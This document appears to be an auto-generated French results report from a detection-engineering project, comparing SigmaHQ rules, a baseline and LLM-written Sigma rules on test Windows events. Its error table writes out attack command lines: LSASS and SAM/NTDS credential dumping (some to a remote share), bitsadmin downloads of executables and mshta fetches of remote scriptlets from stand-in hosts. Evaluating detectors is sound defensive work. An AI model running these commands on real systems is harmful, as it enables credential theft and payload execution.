# Résultats sur le lot test

Fichier écrit par `python -m sigmaforge.final`.

## Comparaison des approches

| Approche | Règles valides | Précision | Rappel | F1 | Fausses alertes par règle |
|---|---|---|---|---|---|
| Règle SigmaHQ | 5/5 | 76% | 95% | 84% | 1.2 |
| Baseline adaptée | 5/5 | 83% | 100% | 91% | 0.8 |
| LLM seul, premier essai | 5/15 | 100% | 23% | 38% | 0.0 |
| LLM seul | 11/15 | 86% | 50% | 63% | 0.3 |
| LLM + RAG, premier essai | 10/15 | 80% | 13% | 23% | 0.1 |
| LLM + RAG | 15/15 | 75% | 50% | 60% | 0.7 |

## Couverture ATT&CK

Part des attaques détectées, par technique.

| Technique | Scénario | Règle SigmaHQ | Baseline adaptée | LLM seul, premier essai | LLM seul | LLM + RAG, premier essai | LLM + RAG |
|---|---|---|---|---|---|---|---|
| T1003.001 | Copie de la mémoire de LSASS par comsvcs | 100% | 100% | 25% | 50% | 0% | 67% |
| T1003.002 | Copie de la base SAM par reg.exe | 100% | 100% | 0% | 25% | 25% | 58% |
| T1003.003 | Copie de la base NTDS par ntdsutil | 100% | 100% | 25% | 50% | 0% | 42% |
| T1197 | Téléchargement par bitsadmin | 100% | 100% | 0% | 33% | 17% | 17% |
| T1218.005 | Exécution de script par mshta | 75% | 100% | 67% | 92% | 25% | 67% |

## Erreurs

Nombre de règles qui se trompent sur chaque événement.

| Événement | Erreur | Commande | Règle SigmaHQ | Baseline adaptée | LLM seul, premier essai | LLM seul | LLM + RAG, premier essai | LLM + RAG |
|---|---|---|---|---|---|---|---|---|
| t1003_001_lsass-test-a1 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll #24 620 C:\Users\Public\log.txt full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 |
| t1003_001_lsass-test-a2 | attaque ratée | `r.exe C:\Windows\System32\comsvcs.dll, MiniDump 688 C:\Users\Public\a.dmp full` | 0/1 | 0/1 | 3/3 | 3/3 | 3/3 | 3/3 |
| t1003_001_lsass-test-a3 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 756 \\203.0.113.5\s\l.dmp full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 |
| t1003_001_lsass-test-a4 | attaque ratée | `"C:\Windows\System32\rundll32.exe" comsvcs.dll , MiniDump 804 C:\Windows\Tasks\t.tmp full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 |
| t1003_002_sam-test-a1 | attaque ratée | `reg  export HKLM\sam C:\Users\frack113\AppData\Local\Temp\sam` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 |
| t1003_002_sam-test-a2 | attaque ratée | `reg  save HKLM\SYSTEM C:\Windows\Temp\SYSTEM_HIVE` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 |
| t1003_002_sam-test-a3 | attaque ratée | `r.exe save HKLM\SAM C:\Users\Public\s` | 0/1 | 0/1 | 3/3 | 3/3 | 3/3 | 3/3 |
| t1003_002_sam-test-a4 | attaque ratée | `reg.exe save "HKLM\SECURITY" \\203.0.113.5\s\sec /y` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 2/3 |
| t1003_002_sam-test-n1 | fausse alerte | `reg save HKLM\SOFTWARE\Fabrikam E:\Sauvegardes\fabrikam.hiv` | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 2/3 |
| t1003_002_sam-test-n2 | fausse alerte | `reg export HKCU\Software\Classes classes.reg` | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 1/3 |
| t1003_002_sam-test-n3 | fausse alerte | `reg add HKLM\SYSTEM\CurrentControlSet\Services\Contoso /v Start /t REG_DWORD /d 2 /f` | 0/1 | 0/1 | 0/3 | 1/3 | 1/3 | 1/3 |
| t1003_002_sam-test-n4 | fausse alerte | `reg save HKLM\SYSTEM E:\Sauvegardes\system.hiv /y` | 1/1 | 0/1 | 0/3 | 1/3 | 1/3 | 2/3 |
| t1003_003_ntds-test-a1 | attaque ratée | `n.exe "ac i ntds" "ifm" "create full C:\Users\Public\b" q q` | 0/1 | 0/1 | 3/3 | 3/3 | 3/3 | 3/3 |
| t1003_003_ntds-test-a2 | attaque ratée | `ntdsutil.exe "ac i ntds" "ifm" "create full C:\PerfLogs\1" q q` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 |
| t1003_003_ntds-test-a3 | attaque ratée | `ntdsutil "activate instance ntds" "ifm" "create sysvol full C:\Users\Public\Documents\s" q q` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 |
| t1003_003_ntds-test-a4 | attaque ratée | `ntdsutil "ac i ntds" "ifm" "cr fu C:\Windows\Tasks\w" q q` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 2/3 |
| t1003_003_ntds-test-n1 | fausse alerte | `ntdsutil "activate instance ntds" "semantic database analysis" go quit quit` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 |
| t1003_003_ntds-test-n2 | fausse alerte | `ntdsutil "activate instance ntds" files integrity quit quit` | 1/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 |
| t1003_003_ntds-test-n4 | fausse alerte | `ntdsutil "activate instance ntds" ifm "create full E:\IFM\DC-Lyon" quit quit` | 1/1 | 1/1 | 0/3 | 1/3 | 0/3 | 2/3 |
| t1197_bitsadmin-test-a1 | attaque ratée | `bitsadmin  /transfer n https://12.34.45.67/calc.dll C:\Users\Public\calc.dll` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 2/3 |
| t1197_bitsadmin-test-a2 | attaque ratée | `bitsadmin  /transfer n https://www.atomicredteam.io/atomic-red-team/atomics/T1218.011 hello.html` | 0/1 | 0/1 | 3/3 | 3/3 | 3/3 | 3/3 |
| t1197_bitsadmin-test-a3 | attaque ratée | `bitsadmin  /transfer n https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1047/bin/calc.dll C:\Users\xodih\AppData\Local\Temp\calc.dll` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 2/3 |
| t1197_bitsadmin-test-a4 | attaque ratée | `svc.exe /transfer upd http://198.51.100.7/x.exe C:\Users\Public\x.exe` | 0/1 | 0/1 | 3/3 | 3/3 | 3/3 | 3/3 |
| t1197_bitsadmin-test-n3 | fausse alerte | `bitsadmin /transfer export /upload /priority normal http://sauvegarde.corp.local/in/rapport.zip D:\Exports\rapport.zip` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 |
| t1197_bitsadmin-test-n4 | fausse alerte | `bitsadmin /transfer pilotes /download /priority foreground http://deploy.corp.local/pilotes/imprimante.cab C:\Windows\Temp\imprimante.cab` | 1/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 |
| t1218_005_mshta-test-a1 | attaque ratée | `mshta.exe  javascript:a=(GetObject('script:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.005/src/mshta.sct')).Exec();close(…` | 0/1 | 0/1 | 1/3 | 0/3 | 2/3 | 0/3 |
| t1218_005_mshta-test-a2 | attaque ratée | `"C:\windows\system32\mshta.exe" "C:\Users\wardog\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\T1218.005.hta"` | 1/1 | 0/1 | 1/3 | 0/3 | 2/3 | 3/3 |
| t1218_005_mshta-test-a3 | attaque ratée | `MSHTA HTTPS://example.net/promo.hta` | 0/1 | 0/1 | 1/3 | 1/3 | 3/3 | 1/3 |
| t1218_005_mshta-test-a4 | attaque ratée | `mshta vbscript:Close(Execute("GetObject(""script:http://198.51.100.7/a.sct"")"))` | 0/1 | 0/1 | 1/3 | 0/3 | 2/3 | 0/3 |
| t1218_005_mshta-test-n1 | fausse alerte | `mshta.exe "C:\Program Files\Fabrikam\Inventaire\accueil.hta"` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 |
| t1218_005_mshta-test-n2 | fausse alerte | `mshta.exe \\srv-apps.corp.local\deploiement\installer.hta` | 0/1 | 1/1 | 0/3 | 0/3 | 0/3 | 1/3 |
